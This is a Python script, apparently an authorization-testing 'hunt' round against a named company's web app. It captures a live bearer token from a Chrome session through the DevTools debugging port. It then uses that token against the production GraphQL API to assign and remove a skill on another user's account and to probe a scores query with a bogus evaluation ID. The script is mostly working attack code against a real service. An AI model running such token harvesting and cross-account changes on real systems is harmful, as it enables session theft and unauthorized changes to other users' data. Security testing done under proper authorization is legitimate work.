"""Hunt round 4:
1. bulk assign skill 25943 to OTHER user -> read OTHER skills -> bulk remove.
2. userWorkflowScores(VendorId=201, LocationId=Remote, EvaluationId=bogus).
Passive token listener."""
import json, time, urllib.request, urllib.error, sys, base64
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
socks = []
for t in mine:
    s = websocket.create_connection(t["webSocketDebuggerUrl"], timeout=10)
    s.settimeout(0.3)
    s.send(json.dumps({"id": 1, "method": "Network.enable", "params": {}}))
    socks.append(s)
tok = ""

def listen_token(seconds):
    global tok
    tok = ""
    end = time.time() + seconds
    while time.time() < end and not tok:
        for s in socks:
            try: raw = s.recv()
            except websocket.WebSocketTimeoutException: continue
            except Exception: continue
            try: m = json.loads(raw)
            except Exception: continue
            if m.get("method") != "Network.requestWillBeSent": continue
            req = (m.get("params") or {}).get("request") or {}
            for k, v in (req.get("headers") or {}).items():
                if k.lower() == "authorization" and v.lower().startswith("bearer "):
                    tok = v[7:]
            if tok: break
    return tok

print("passive listen...", flush=True)
assert listen_token(180), "no token"
for s in socks:
    try: s.close()
    except Exception: pass

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
sub = b64d(tok.split(".")[1]).get("sub")
print("sub:", sub, "exp-in:", b64d(tok.split(".")[1]).get("exp", 0) - int(time.time()), flush=True)
OTHER = "00185492-894c-4588-b1fa-dd6c72952397"
today = time.strftime("%Y-%m-%d", time.gmtime())

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None, timeout=30):
    body = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    r = urllib.request.Request(GQL, data=body, method="POST",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def show(label, st, t, n=800):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

def read_skills(uid, label):
    q = """query GetAnnotatorAccount($userId: String, $page: Int, $perPage: Int) {
      aamAnnotators(filter: {vendorId: [], skillId: [], status: "", nameContains: "", userId: $userId, sortBy: "", orderBy: "", full: true}, page: $page, perPage: $perPage) {
        accounts { userId skills { skillId skillName value certification } }
      } }"""
    st, t = gql("GetAnnotatorAccount", q, {"userId": uid, "page": 0, "perPage": 1})
    cur = None
    try: cur = json.loads(t)["data"]["aamAnnotators"]["accounts"][0]["skills"]
    except Exception: pass
    print(f"{label}: {cur}", flush=True)
    return cur

def bulk(users, updates, removals, label):
    q = ('mutation bulkSkillUpdate { aamUsersSkillBatchUpdate(body: {reason: "authz-probe", '
         'users: %s, skillRemovals: %s, skillUpdates: %s}) { modifiedUsers errors { error userRef } } }'
         % (json.dumps(users), json.dumps(removals), json.dumps(updates)))
    return show(label, *gql("bulkSkillUpdate", q), 700)

before = read_skills(OTHER, "OTHER SKILLS BEFORE")
bulk([OTHER], ["25943"], [], "bulk ASSIGN 25943 to OTHER")
mid = read_skills(OTHER, "OTHER SKILLS AFTER ASSIGN")
bulk([OTHER], [], ["25943"], "bulk REMOVE 25943 from OTHER (revert)")
after = read_skills(OTHER, "OTHER SKILLS AFTER REVERT")
print("other restored:", after == before, "| had 25943 mid:", bool(mid and any(str(s["skillId"]) == "25943" for s in mid)), flush=True)

# userWorkflowScores with real location, bogus evaluation id
show("userWorkflowScores(Remote, bogus eval)", *gql("Dyn",
    "query Dyn($VendorId: String!, $LocationId: String!, $EvaluationId: String!, $StartDate: String, $EndDate: String, $offset: Int, $limit: Int) { userWorkflowScores(VendorId: $VendorId, LocationId: $LocationId, EvaluationId: $EvaluationId, StartDate: $StartDate, EndDate: $EndDate, offset: $offset, limit: $limit) { __typename } }",
    {"VendorId": "201", "LocationId": "Remote", "EvaluationId": "00000000-0000-0000-0000-000000000000",
     "StartDate": today + "T00:00:00Z", "EndDate": today + "T23:59:59Z", "offset": 0, "limit": 2}, timeout=60), 600)
print("\nDONE")
